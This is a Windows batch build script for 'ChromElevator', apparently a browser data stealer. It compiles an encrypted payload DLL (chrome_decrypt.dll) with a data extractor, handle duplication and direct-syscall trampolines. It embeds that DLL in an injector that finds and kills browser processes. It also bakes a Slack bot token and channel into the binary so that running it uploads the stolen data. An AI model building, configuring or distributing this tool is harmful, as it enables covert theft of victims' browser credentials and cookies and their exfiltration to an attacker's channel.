@echo off
setlocal enabledelayedexpansion

:: =============================================================================
:: ChromElevator Build System
::
::   make.bat                              Build with the saved Slack settings
::   make.bat -t xoxb-... -c C0123456789   Build with these Slack settings
::   make.bat config                       Prompt for the Slack bot token / channel
::   make.bat clean                        Remove build artifacts
::   make.bat build_target_only
::   make.bat build_encryptor_only
::
:: The Slack bot token and channel ID are compiled into the executable, so a
:: plain double-click of chromelevator.exe uploads everything to that channel.
:: No credentials are stored in this file - supply them with -t / -c, the
:: environment, or "make.bat config". Without them the binary still extracts
:: data but skips the upload.
::
:: Passing -t / -c saves the values to slack.local.bat (gitignored), so later
:: plain "make.bat" runs reuse them. You can also set them in the environment:
::   set SLACK_BOT_TOKEN=xoxb-...
::   set SLACK_CHANNEL_ID=C0123456789
::   make.bat
:: =============================================================================

:: -----------------------------------------------------------------------------
:: Slack configuration
::
:: Precedence: -t/-c arguments > environment > slack.local.bat > defaults below
:: -----------------------------------------------------------------------------
set "ENV_SLACK_BOT_TOKEN=%SLACK_BOT_TOKEN%"
set "ENV_SLACK_CHANNEL_ID=%SLACK_CHANNEL_ID%"

if exist "slack.local.bat" call "slack.local.bat"

:: Environment variables win over the saved file.
if defined ENV_SLACK_BOT_TOKEN set "SLACK_BOT_TOKEN=%ENV_SLACK_BOT_TOKEN%"
if defined ENV_SLACK_CHANNEL_ID set "SLACK_CHANNEL_ID=%ENV_SLACK_CHANNEL_ID%"

if not defined SLACK_BOT_TOKEN set "SLACK_BOT_TOKEN="
if not defined SLACK_CHANNEL_ID set "SLACK_CHANNEL_ID="

set "BUILD_DIR=build"
set "SRC_DIR=src"
set "LIBS_DIR=libs"
set "FINAL_EXE_NAME=chromelevator.exe"
set "PAYLOAD_DLL_NAME=chrome_decrypt.dll"
set "ENCRYPTOR_EXE_NAME=encryptor.exe"
set "PAYLOAD_HEADER=payload_data.hpp"
set "SLACK_CONFIG_HEADER=slack_config.hpp"

:: Compiler Flags
set "CFLAGS_COMMON=/nologo /W3 /WX- /O1 /Os /MT /GS- /Gy /GL /GR- /Gw /Zc:threadSafeInit-"
set "CFLAGS_CPP=/std:c++17 /EHsc"
set "CFLAGS_SQLITE=/nologo /W0 /O1 /Os /MT /GS- /Gy /GL /DSQLITE_OMIT_LOAD_EXTENSION"

:: Linker Flags
set "LFLAGS_COMMON=/NOLOGO /LTCG /OPT:REF /OPT:ICF /DYNAMICBASE /NXCOMPAT /INCREMENTAL:NO"
set "LFLAGS_MERGE=/MERGE:.rdata=.text"

:: Create build directory
if not exist "%BUILD_DIR%" mkdir "%BUILD_DIR%"

:: -----------------------------------------------------------------------------
:: Parse command line arguments
:: -----------------------------------------------------------------------------
set "MODE=build"
set "SAVE_SLACK="
set "TOKEN_FROM_ARGS="
set "CHANNEL_FROM_ARGS="

:parse_args
if "%~1"=="" goto :args_done
set "ARG=%~1"

if /i "%ARG%"=="clean"                ( set "MODE=clean" & shift & goto :parse_args )
if /i "%ARG%"=="config"               ( set "MODE=config" & shift & goto :parse_args )
if /i "%ARG%"=="build"                ( set "MODE=build" & shift & goto :parse_args )
if /i "%ARG%"=="build_target_only"    ( set "MODE=build_target" & shift & goto :parse_args )
if /i "%ARG%"=="build_encryptor_only" ( set "MODE=build_encryptor" & shift & goto :parse_args )
if /i "%ARG%"=="-t"                   goto :arg_token
if /i "%ARG%"=="--token"              goto :arg_token
if /i "%ARG%"=="--slack-token"        goto :arg_token
if /i "%ARG%"=="-c"                   goto :arg_channel
if /i "%ARG%"=="--channel"            goto :arg_channel
if /i "%ARG%"=="--slack-channel"      goto :arg_channel
if /i "%ARG%"=="-h"                   goto :usage
if /i "%ARG%"=="--help"               goto :usage
if /i "%ARG%"=="/?"                   goto :usage

:: --token=value / --channel=value form
if /i "!ARG:~0,8!"=="--token=" (
    set "SLACK_BOT_TOKEN=!ARG:~8!"
    set "TOKEN_FROM_ARGS=1"
    set "SAVE_SLACK=1"
    shift
    goto :parse_args
)
if /i "!ARG:~0,10!"=="--channel=" (
    set "SLACK_CHANNEL_ID=!ARG:~10!"
    set "CHANNEL_FROM_ARGS=1"
    set "SAVE_SLACK=1"
    shift
    goto :parse_args
)

echo.
echo [-] Unknown argument: %ARG%
goto :usage

:arg_token
shift
if "%~1"=="" (
    echo.
    echo [-] -t requires a token value, e.g. -t xoxb-1234-5678-abcdef
    goto :usage
)
set "SLACK_BOT_TOKEN=%~1"
set "TOKEN_FROM_ARGS=1"
set "SAVE_SLACK=1"
shift
goto :parse_args

:arg_channel
shift
if "%~1"=="" (
    echo.
    echo [-] -c requires a channel ID, e.g. -c C0123456789
    goto :usage
)
set "SLACK_CHANNEL_ID=%~1"
set "CHANNEL_FROM_ARGS=1"
set "SAVE_SLACK=1"
shift
goto :parse_args

:usage
echo.
echo =============================================================================
echo  ChromElevator build
echo =============================================================================
echo.
echo   make.bat                              Build with the saved Slack settings
echo   make.bat -t xoxb-... -c C0123456789   Build with these Slack settings
echo   make.bat config                       Prompt for the Slack bot token / channel
echo   make.bat clean                        Remove build artifacts
echo   make.bat build_target_only            Build payload and injector only
echo   make.bat build_encryptor_only         Build the encryptor only
echo.
echo   -t, --token ^<xoxb-...^>    Slack bot token to compile in
echo   -c, --channel ^<C...^>      Slack channel ID to compile in
echo.
echo   Values passed with -t / -c are saved to slack.local.bat and reused by
echo   later builds. The bot must be a member of the channel and needs the
echo   files:write scope.
echo.
exit /b 1

:args_done
if defined SAVE_SLACK call :save_slack_config

if /i "%MODE%"=="clean"           goto :clean
if /i "%MODE%"=="config"          goto :configure
if /i "%MODE%"=="build_target"    goto :build_target
if /i "%MODE%"=="build_encryptor" goto :build_encryptor
goto :full_build


:full_build
call :gen_slack_config
call :compile_sqlite
call :compile_payload
call :compile_encryptor
call :encrypt_payload
call :compile_injector
goto :done

:configure
echo.
echo =============================================================================
echo  Slack configuration
echo =============================================================================
echo.
echo  Current bot token  : %SLACK_BOT_TOKEN%
echo  Current channel ID : %SLACK_CHANNEL_ID%
echo.
echo  Leave a value empty to keep the current one.
echo.
set "NEW_TOKEN="
set "NEW_CHANNEL="
set /p "NEW_TOKEN=  Bot token (xoxb-...): "
set /p "NEW_CHANNEL=  Channel ID (C...): "
if not "!NEW_TOKEN!"=="" set "SLACK_BOT_TOKEN=!NEW_TOKEN!"
if not "!NEW_CHANNEL!"=="" set "SLACK_CHANNEL_ID=!NEW_CHANNEL!"
echo.
echo  Using token   : %SLACK_BOT_TOKEN%
echo  Using channel : %SLACK_CHANNEL_ID%
echo.
call :save_slack_config
call :gen_slack_config
echo [+] Wrote %BUILD_DIR%\%SLACK_CONFIG_HEADER%
echo [+] Saved settings to slack.local.bat
echo.
goto :eof

:save_slack_config
> "slack.local.bat" (
    echo @echo off
    echo :: Saved by make.bat - Slack settings for this checkout.
    echo :: Delete this file to fall back to the defaults in make.bat.
    echo set "SLACK_BOT_TOKEN=%SLACK_BOT_TOKEN%"
    echo set "SLACK_CHANNEL_ID=%SLACK_CHANNEL_ID%"
)
goto :eof

:clean
echo Cleaning build directory...
if exist "%BUILD_DIR%" rd /s /q "%BUILD_DIR%"
if exist "%FINAL_EXE_NAME%" del /q "%FINAL_EXE_NAME%"
echo Clean complete.
goto :eof

:build_encryptor
call :compile_sqlite
echo [1/2] Compiling ChaCha20...
cl %CFLAGS_COMMON% %CFLAGS_CPP% /c "%SRC_DIR%\crypto\chacha20.cpp" /Fo"%BUILD_DIR%\chacha20.obj"
echo [2/2] Compiling Encryptor...
cl %CFLAGS_COMMON% %CFLAGS_CPP% /Fe"%BUILD_DIR%\%ENCRYPTOR_EXE_NAME%" ^
    "%SRC_DIR%\tools\encryptor.cpp" "%BUILD_DIR%\chacha20.obj" ^
    /link %LFLAGS_COMMON% bcrypt.lib
echo Encryptor built: %BUILD_DIR%\%ENCRYPTOR_EXE_NAME%
goto :eof

:build_target
call :gen_slack_config
call :compile_sqlite
call :compile_payload
call :encrypt_payload
call :compile_injector
echo.
echo =============================================================================
echo [+] Build Complete: %FINAL_EXE_NAME%
for %%A in (".\%FINAL_EXE_NAME%") do echo [+] Binary Size: %%~zA bytes
echo =============================================================================
goto :eof

:: =============================================================================
:: BUILD SUBROUTINES
:: =============================================================================

:gen_slack_config
echo [0/5] Writing Slack configuration...
> "%BUILD_DIR%\%SLACK_CONFIG_HEADER%" (
    echo // Generated by make.bat - do not edit by hand.
    echo #pragma once
    echo.
    echo #define SLACK_DEFAULT_TOKEN "%SLACK_BOT_TOKEN%"
    echo #define SLACK_DEFAULT_CHANNEL "%SLACK_CHANNEL_ID%"
)
goto :eof

:compile_sqlite
echo [1/5] Compiling SQLite3...
cl %CFLAGS_SQLITE% /c "%LIBS_DIR%\sqlite\sqlite3.c" /Fo"%BUILD_DIR%\sqlite3.obj" 2>nul
lib /NOLOGO /LTCG /OUT:"%BUILD_DIR%\sqlite3.lib" "%BUILD_DIR%\sqlite3.obj" >nul
goto :eof

:compile_payload
echo [2/5] Compiling Payload...
cl %CFLAGS_COMMON% /std:c++17 /EHs-c- /c "%SRC_DIR%\sys\bootstrap.cpp" /Fo"%BUILD_DIR%\bootstrap.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%LIBS_DIR%\sqlite" /c "%SRC_DIR%\payload\payload_main.cpp" /Fo"%BUILD_DIR%\payload_main.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /c "%SRC_DIR%\com\elevator.cpp" /Fo"%BUILD_DIR%\elevator.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /c "%SRC_DIR%\payload\pipe_client.cpp" /Fo"%BUILD_DIR%\pipe_client.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%LIBS_DIR%\sqlite" /c "%SRC_DIR%\payload\data_extractor.cpp" /Fo"%BUILD_DIR%\data_extractor.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /c "%SRC_DIR%\crypto\aes_gcm.cpp" /Fo"%BUILD_DIR%\aes_gcm.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /c "%SRC_DIR%\crypto\chacha20.cpp" /Fo"%BUILD_DIR%\chacha20.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /c "%SRC_DIR%\payload\handle_duplicator.cpp" /Fo"%BUILD_DIR%\handle_duplicator.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /c "%SRC_DIR%\sys\internal_api.cpp" /Fo"%BUILD_DIR%\internal_api_payload.obj"

:: Compile syscall trampoline for payload DLL
if "%VSCMD_ARG_TGT_ARCH%"=="arm64" (
    armasm64.exe -nologo "%SRC_DIR%\sys\syscall_trampoline_arm64.asm" -o "%BUILD_DIR%\syscall_trampoline_payload.obj"
) else (
    ml64.exe /nologo /c /Fo"%BUILD_DIR%\syscall_trampoline_payload.obj" "%SRC_DIR%\sys\syscall_trampoline_x64.asm"
)

link %LFLAGS_COMMON% %LFLAGS_MERGE% /DLL /OUT:"%BUILD_DIR%\%PAYLOAD_DLL_NAME%" ^
    "%BUILD_DIR%\payload_main.obj" "%BUILD_DIR%\bootstrap.obj" "%BUILD_DIR%\elevator.obj" ^
    "%BUILD_DIR%\pipe_client.obj" "%BUILD_DIR%\data_extractor.obj" "%BUILD_DIR%\aes_gcm.obj" ^
    "%BUILD_DIR%\chacha20.obj" "%BUILD_DIR%\handle_duplicator.obj" ^
    "%BUILD_DIR%\internal_api_payload.obj" "%BUILD_DIR%\syscall_trampoline_payload.obj" ^
    "%BUILD_DIR%\sqlite3.lib" ^
    bcrypt.lib ole32.lib oleaut32.lib shell32.lib version.lib comsuppw.lib crypt32.lib advapi32.lib kernel32.lib user32.lib libvcruntime.lib libucrt.lib
goto :eof

:compile_encryptor
echo [3/5] Compiling Encryptor...
cl %CFLAGS_COMMON% %CFLAGS_CPP% /Fe"%BUILD_DIR%\%ENCRYPTOR_EXE_NAME%" ^
    "%SRC_DIR%\tools\encryptor.cpp" "%BUILD_DIR%\chacha20.obj" ^
    /link %LFLAGS_COMMON% bcrypt.lib
goto :eof

:encrypt_payload
echo [4/5] Encrypting Payload + Generating Embedded Header...
"%BUILD_DIR%\%ENCRYPTOR_EXE_NAME%" "%BUILD_DIR%\%PAYLOAD_DLL_NAME%" "%BUILD_DIR%\chrome_decrypt.enc" "%BUILD_DIR%\%PAYLOAD_HEADER%"
goto :eof

:compile_injector
echo [5/5] Compiling Injector...
if "%VSCMD_ARG_TGT_ARCH%"=="arm64" (
    armasm64.exe -nologo "%SRC_DIR%\sys\syscall_trampoline_arm64.asm" -o "%BUILD_DIR%\syscall_trampoline.obj"
) else (
    ml64.exe /nologo /c /Fo"%BUILD_DIR%\syscall_trampoline.obj" "%SRC_DIR%\sys\syscall_trampoline_x64.asm"
)

cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\injector\injector_main.cpp" /Fo"%BUILD_DIR%\injector_main.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\injector\browser_discovery.cpp" /Fo"%BUILD_DIR%\browser_discovery.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\injector\browser_terminator.cpp" /Fo"%BUILD_DIR%\browser_terminator.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\injector\process_manager.cpp" /Fo"%BUILD_DIR%\process_manager.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\injector\pipe_server.cpp" /Fo"%BUILD_DIR%\pipe_server.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\injector\injector.cpp" /Fo"%BUILD_DIR%\injector.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\slack\slack_uploader.cpp" /Fo"%BUILD_DIR%\slack_uploader.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\slack\zip_writer.cpp" /Fo"%BUILD_DIR%\zip_writer.obj"
cl %CFLAGS_COMMON% %CFLAGS_CPP% /I"%BUILD_DIR%" /c "%SRC_DIR%\sys\internal_api.cpp" /Fo"%BUILD_DIR%\internal_api.obj"

link %LFLAGS_COMMON% %LFLAGS_MERGE% /OUT:".\%FINAL_EXE_NAME%" ^
    "%BUILD_DIR%\injector_main.obj" "%BUILD_DIR%\browser_discovery.obj" ^
    "%BUILD_DIR%\browser_terminator.obj" "%BUILD_DIR%\process_manager.obj" ^
    "%BUILD_DIR%\pipe_server.obj" "%BUILD_DIR%\injector.obj" ^
    "%BUILD_DIR%\slack_uploader.obj" "%BUILD_DIR%\zip_writer.obj" ^
    "%BUILD_DIR%\internal_api.obj" "%BUILD_DIR%\chacha20.obj" ^
    "%BUILD_DIR%\syscall_trampoline.obj" ^
    version.lib shell32.lib advapi32.lib user32.lib bcrypt.lib winhttp.lib
goto :eof

:done
echo.
echo =============================================================================
echo [+] Build Complete: %FINAL_EXE_NAME%
for %%A in (".\%FINAL_EXE_NAME%") do echo [+] Binary Size: %%~zA bytes
echo =============================================================================
echo.
echo Cleaning up build artifacts...

:: Clean up intermediate files, keep only essential outputs
del /q "%BUILD_DIR%\*.obj" 2>nul
del /q "%BUILD_DIR%\*.lib" 2>nul
del /q "%BUILD_DIR%\*.exp" 2>nul
del /q "%BUILD_DIR%\%ENCRYPTOR_EXE_NAME%" 2>nul
del /q "%BUILD_DIR%\%PAYLOAD_HEADER%" 2>nul

:: Clean up root directory artifacts (only in full build, not CI)
del /q "*.obj" 2>nul

echo [+] Cleaned intermediate object files
echo [+] Removed temporary artifacts
echo.
echo Build artifacts: %FINAL_EXE_NAME% + %BUILD_DIR%\chrome_decrypt.dll + %BUILD_DIR%\chrome_decrypt.enc
goto :eof
